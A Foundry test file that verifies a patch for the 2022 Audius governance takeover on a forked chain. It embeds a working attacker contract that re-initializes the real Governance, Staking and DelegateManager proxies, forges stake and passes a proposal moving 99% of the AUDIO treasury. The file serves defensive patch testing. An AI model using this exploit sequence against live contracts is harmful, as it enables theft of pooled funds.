// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Audius governance takeover (July 2022).
//
// The fix (patch/fix.diff) is Audius's own post-incident Initializable: the logic
// contracts reserve slot 0 for the proxy's `proxyAdmin` (plus two filler slots), keep
// `initialized` / `initializing` in slot 3 (gap 50 -> 47, total layout unchanged) and
// `initializer` requires `msg.sender == proxyAdmin`. It is applied to the Initializable
// compiled into all three logic contracts the attack re-initializes (Governance, Staking,
// DelegateManagerV2). The patched runtimes in patch/runtime/<address>.hex are the patched
// sources compiled with the on-chain contracts' exact compiler settings; they are built
// by crypto-training's scripts/build-poc-patch.mjs and are the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-07-Audius_exp --match-path test/Audius_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
}

interface IGov {
    function initialize(address, uint256, uint256, uint256, uint16, address) external;
    function evaluateProposalOutcome(uint256) external returns (uint8);
    function submitProposal(bytes32, uint256, string calldata, bytes calldata, string calldata, string calldata)
        external
        returns (uint256);
    function submitVote(uint256, uint8) external;
    function getGuardianAddress() external view returns (address);
    function getVotingPeriod() external view returns (uint256);
    function getVotingQuorumPercent() external view returns (uint256);
    function getRegistryAddress() external view returns (address);
    function getMaxInProgressProposals() external view returns (uint16);
    function getExecutionDelay() external view returns (uint256);
    function getStakingAddress() external view returns (address);
}

interface IStakingMin {
    function initialize(address _tokenAddress, address _governanceAddress) external;
    function totalStaked() external view returns (uint256);
    function token() external view returns (address);
    function getGovernanceAddress() external view returns (address);
}

interface IDelegateMgr {
    function initialize(address _tokenAddress, address _governanceAddress, uint256 _undelegateLockupDuration)
        external;
    function setServiceProviderFactoryAddress(address _spFactory) external;
    function delegateStake(address _targetSP, uint256 _amount) external returns (uint256);
    function getGovernanceAddress() external view returns (address);
    function getUndelegateLockupDuration() external view returns (uint256);
}

address constant AUDIO = 0x18aAA7115705e8be94bfFEBDE57Af9BFc265B998;
address constant GOVERNANCE = 0x4DEcA517D6817B6510798b7328F2314d3003AbAC; // proxy (treasury)
address constant STAKING = 0xe6D97B2099F142513be7A2a068bE040656Ae4591; // proxy
address constant DELEGATE_MANAGER = 0x4d7968ebfD390D5E7926Cb3587C39eFf2F9FB225; // proxy

// Logic contracts behind the three proxies at the fork block (the bundle's vulnerable code).
address constant GOVERNANCE_LOGIC = 0x35dD16dFA4ea1522c29DdD087E8F076Cad0AE5E8;
address constant STAKING_LOGIC = 0xEA10Fd3536FcE6A5d40d55c790b96df33B26702f;
address constant DELEGATE_MANAGER_LOGIC = 0xF24AEAb628493f82742Db68596b532Ab8A141057;

/// The DeFiHackLabs attack from test/Audius_exp.sol (Tx1-Tx3), moved into its own
/// contract so it can run against both versions. The AUDIO->ETH swap (Tx4) is left out:
/// the harm is the AUDIO leaving the treasury.
contract AudiusAttacker {
    uint256 public stealAmount;

    // Tx1: re-initialize Governance, clear the stale proposal, submit the drain proposal,
    // re-initialize Staking + DelegateManagerV2 and mint a fake 1e31 delegation.
    function tx1() external {
        IGov(GOVERNANCE).initialize(address(this), 3, 0, 1, 4, address(this));
        IGov(GOVERNANCE).evaluateProposalOutcome(84);
        stealAmount = IERC20Min(AUDIO).balanceOf(GOVERNANCE) * 99 / 1e2;
        IGov(GOVERNANCE).submitProposal(
            bytes32(uint256(3078)), 0, "transfer(address,uint256)", abi.encode(address(this), stealAmount), "Hello", "World"
        );
        IStakingMin(STAKING).initialize(address(this), address(this));
        IDelegateMgr(DELEGATE_MANAGER).initialize(address(this), address(this), 1);
        IDelegateMgr(DELEGATE_MANAGER).setServiceProviderFactoryAddress(address(this));
        IDelegateMgr(DELEGATE_MANAGER).delegateStake(address(this), 1e31);
    }

    // Tx2: vote Yes with the fake stake.
    function tx2() external {
        IGov(GOVERNANCE).submitVote(85, 2);
    }

    // Tx3: evaluate -> executes AUDIO.transfer(this, 99% of treasury).
    function tx3() external {
        IGov(GOVERNANCE).evaluateProposalOutcome(85);
    }

    // Callbacks the re-initialized contracts make into the attacker (as in the original PoC).
    function getContract(bytes32) external pure returns (address) {
        return AUDIO;
    }

    function isGovernanceAddress() external pure returns (bool) {
        return true;
    }

    function getExecutionDelay() external pure returns (uint256) {
        return 0;
    }

    function getVotingPeriod() external pure returns (uint256) {
        return 0;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }

    function validateAccountStakeBalance(address) external pure {}
}

contract AudiusPatchTest is Test {
    string constant RT_GOVERNANCE = "patch/runtime/0x35dd16dfa4ea1522c29ddd087e8f076cad0ae5e8.hex";
    string constant RT_STAKING = "patch/runtime/0xea10fd3536fce6a5d40d55c790b96df33b26702f.hex";
    string constant RT_DELEGATE_MANAGER = "patch/runtime/0xf24aeab628493f82742db68596b532ab8a141057.hex";
    bytes32 constant IMPLEMENTATION_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_201_793);
        vm.label(AUDIO, "AUDIO");
        vm.label(GOVERNANCE, "GovernanceProxy");
        vm.label(STAKING, "StakingProxy");
        vm.label(DELEGATE_MANAGER, "DelegateManagerV2Proxy");
    }

    function _etch(address target, string memory file) internal {
        vm.etch(target, vm.parseBytes(vm.trim(vm.readFile(file))));
    }

    function _applyPatch() internal {
        _etch(GOVERNANCE_LOGIC, RT_GOVERNANCE);
        _etch(STAKING_LOGIC, RT_STAKING);
        _etch(DELEGATE_MANAGER_LOGIC, RT_DELEGATE_MANAGER);
    }

    function _assertProxiesPointAtEtchedLogic() internal view {
        assertEq(address(uint160(uint256(vm.load(GOVERNANCE, IMPLEMENTATION_SLOT)))), GOVERNANCE_LOGIC);
        assertEq(address(uint160(uint256(vm.load(STAKING, IMPLEMENTATION_SLOT)))), STAKING_LOGIC);
        assertEq(address(uint160(uint256(vm.load(DELEGATE_MANAGER, IMPLEMENTATION_SLOT)))), DELEGATE_MANAGER_LOGIC);
    }

    /// Control: on the original code the attack drains 99% of the treasury.
    function test_vulnerable_treasuryDrained() public {
        _assertProxiesPointAtEtchedLogic();
        uint256 treasuryBefore = IERC20Min(AUDIO).balanceOf(GOVERNANCE);
        AudiusAttacker attacker = new AudiusAttacker();
        attacker.tx1();
        assertEq(IGov(GOVERNANCE).getGuardianAddress(), address(attacker), "attacker became guardian");
        vm.roll(15_201_795);
        attacker.tx2();
        vm.roll(15_201_798);
        attacker.tx3();
        uint256 stolen = IERC20Min(AUDIO).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: treasury before (AUDIO)", treasuryBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker AUDIO", stolen, 18);
        assertEq(stolen, attacker.stealAmount(), "99% of the treasury moved to the attacker");
        assertEq(IERC20Min(AUDIO).balanceOf(GOVERNANCE), treasuryBefore - stolen);
        assertGt(stolen, 18_000_000e18);
    }

    /// Patched: every re-initialize the attack relies on reverts; no parameter, guardian
    /// or treasury balance changes.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 treasuryBefore = IERC20Min(AUDIO).balanceOf(GOVERNANCE);
        address guardianBefore = IGov(GOVERNANCE).getGuardianAddress();
        uint256 votingPeriodBefore = IGov(GOVERNANCE).getVotingPeriod();
        uint256 quorumBefore = IGov(GOVERNANCE).getVotingQuorumPercent();
        address stakingGovBefore = IStakingMin(STAKING).getGovernanceAddress();
        address dmGovBefore = IDelegateMgr(DELEGATE_MANAGER).getGovernanceAddress();

        AudiusAttacker attacker = new AudiusAttacker();

        // The same Tx1 reverts at its first step: Governance.initialize.
        vm.expectRevert(bytes("Only proxy admin can initialize"));
        attacker.tx1();

        // The other two re-inits of Tx1 are blocked on their own as well.
        vm.prank(address(attacker));
        vm.expectRevert(bytes("Only proxy admin can initialize"));
        IStakingMin(STAKING).initialize(address(attacker), address(attacker));
        vm.prank(address(attacker));
        vm.expectRevert(bytes("Only proxy admin can initialize"));
        IDelegateMgr(DELEGATE_MANAGER).initialize(address(attacker), address(attacker), 1);

        uint256 treasuryAfter = IERC20Min(AUDIO).balanceOf(GOVERNANCE);
        emit log_named_decimal_uint("patched: treasury before (AUDIO)", treasuryBefore, 18);
        emit log_named_decimal_uint("patched: treasury after (AUDIO)", treasuryAfter, 18);
        emit log_named_decimal_uint("patched: attacker AUDIO", IERC20Min(AUDIO).balanceOf(address(attacker)), 18);
        assertEq(treasuryAfter, treasuryBefore, "treasury untouched");
        assertEq(IERC20Min(AUDIO).balanceOf(address(attacker)), 0, "attacker got nothing");
        assertEq(IGov(GOVERNANCE).getGuardianAddress(), guardianBefore, "guardian unchanged");
        assertEq(IGov(GOVERNANCE).getVotingPeriod(), votingPeriodBefore, "votingPeriod unchanged");
        assertEq(IGov(GOVERNANCE).getVotingQuorumPercent(), quorumBefore, "quorum unchanged");
        assertEq(IStakingMin(STAKING).getGovernanceAddress(), stakingGovBefore, "staking governance unchanged");
        assertEq(IDelegateMgr(DELEGATE_MANAGER).getGovernanceAddress(), dmGovBefore, "DM governance unchanged");
    }

    /// The patch keeps the storage layout: every live value reads the same through the
    /// patched logic (slot 0 / slot 3 / the shrunk gap shift nothing after Initializable).
    function test_patched_storageLayoutPreserved() public {
        address guardian = IGov(GOVERNANCE).getGuardianAddress();
        address registry = IGov(GOVERNANCE).getRegistryAddress();
        uint256 votingPeriod = IGov(GOVERNANCE).getVotingPeriod();
        uint256 executionDelay = IGov(GOVERNANCE).getExecutionDelay();
        uint256 quorum = IGov(GOVERNANCE).getVotingQuorumPercent();
        uint16 maxInProgress = IGov(GOVERNANCE).getMaxInProgressProposals();
        address stakingAddr = IGov(GOVERNANCE).getStakingAddress();
        uint256 totalStaked = IStakingMin(STAKING).totalStaked();
        address stakingToken = IStakingMin(STAKING).token();
        uint256 lockup = IDelegateMgr(DELEGATE_MANAGER).getUndelegateLockupDuration();

        _applyPatch();

        assertEq(IGov(GOVERNANCE).getGuardianAddress(), guardian);
        assertEq(IGov(GOVERNANCE).getRegistryAddress(), registry);
        assertEq(IGov(GOVERNANCE).getVotingPeriod(), votingPeriod);
        assertEq(IGov(GOVERNANCE).getExecutionDelay(), executionDelay);
        assertEq(IGov(GOVERNANCE).getVotingQuorumPercent(), quorum);
        assertEq(IGov(GOVERNANCE).getMaxInProgressProposals(), maxInProgress);
        assertEq(IGov(GOVERNANCE).getStakingAddress(), stakingAddr);
        assertEq(IStakingMin(STAKING).totalStaked(), totalStaked);
        assertEq(IStakingMin(STAKING).token(), stakingToken);
        assertEq(IDelegateMgr(DELEGATE_MANAGER).getUndelegateLockupDuration(), lockup);
        emit log_named_uint("patched: votingPeriod (blocks)", votingPeriod);
        emit log_named_uint("patched: quorum %", quorum);
        emit log_named_decimal_uint("patched: Staking.totalStaked (AUDIO)", totalStaked, 18);
        emit log_named_address("patched: guardian", guardian);
        emit log_named_address("patched: registry", registry);
    }

    /// The proxy admin (the Governance proxy itself) can still initialize, exactly once —
    /// the upgradeTo + initialize flow Audius used to restore its contracts. At the fork
    /// block the attacker's first (failed) attempt had already set guardian and registry to
    /// its own contract, so this is also how the real values get written back. After that the
    /// "already initialized" guard holds even for the admin.
    function test_patched_proxyAdminInitializesOnce() public {
        _applyPatch();
        address newRegistry = makeAddr("registry");
        address newGuardian = makeAddr("guardian");

        // The proxy keeps its admin in slot 0; the patched Initializable reads it there.
        assertEq(address(uint160(uint256(vm.load(GOVERNANCE, bytes32(0))))), GOVERNANCE, "proxy admin");

        vm.prank(GOVERNANCE);
        IGov(GOVERNANCE).initialize(newRegistry, 1000, 100, 10, 20, newGuardian);
        assertEq(IGov(GOVERNANCE).getRegistryAddress(), newRegistry);
        assertEq(IGov(GOVERNANCE).getGuardianAddress(), newGuardian);
        assertEq(IGov(GOVERNANCE).getVotingPeriod(), 1000);
        assertEq(IGov(GOVERNANCE).getExecutionDelay(), 100);
        assertEq(IGov(GOVERNANCE).getVotingQuorumPercent(), 10);

        vm.prank(GOVERNANCE);
        vm.expectRevert(bytes("Contract instance has already been initialized"));
        IGov(GOVERNANCE).initialize(newRegistry, 3, 0, 1, 4, address(0xBEEF));
        assertEq(IGov(GOVERNANCE).getGuardianAddress(), newGuardian, "guardian unchanged");
        assertEq(IGov(GOVERNANCE).getVotingQuorumPercent(), 10, "quorum unchanged");
    }
}
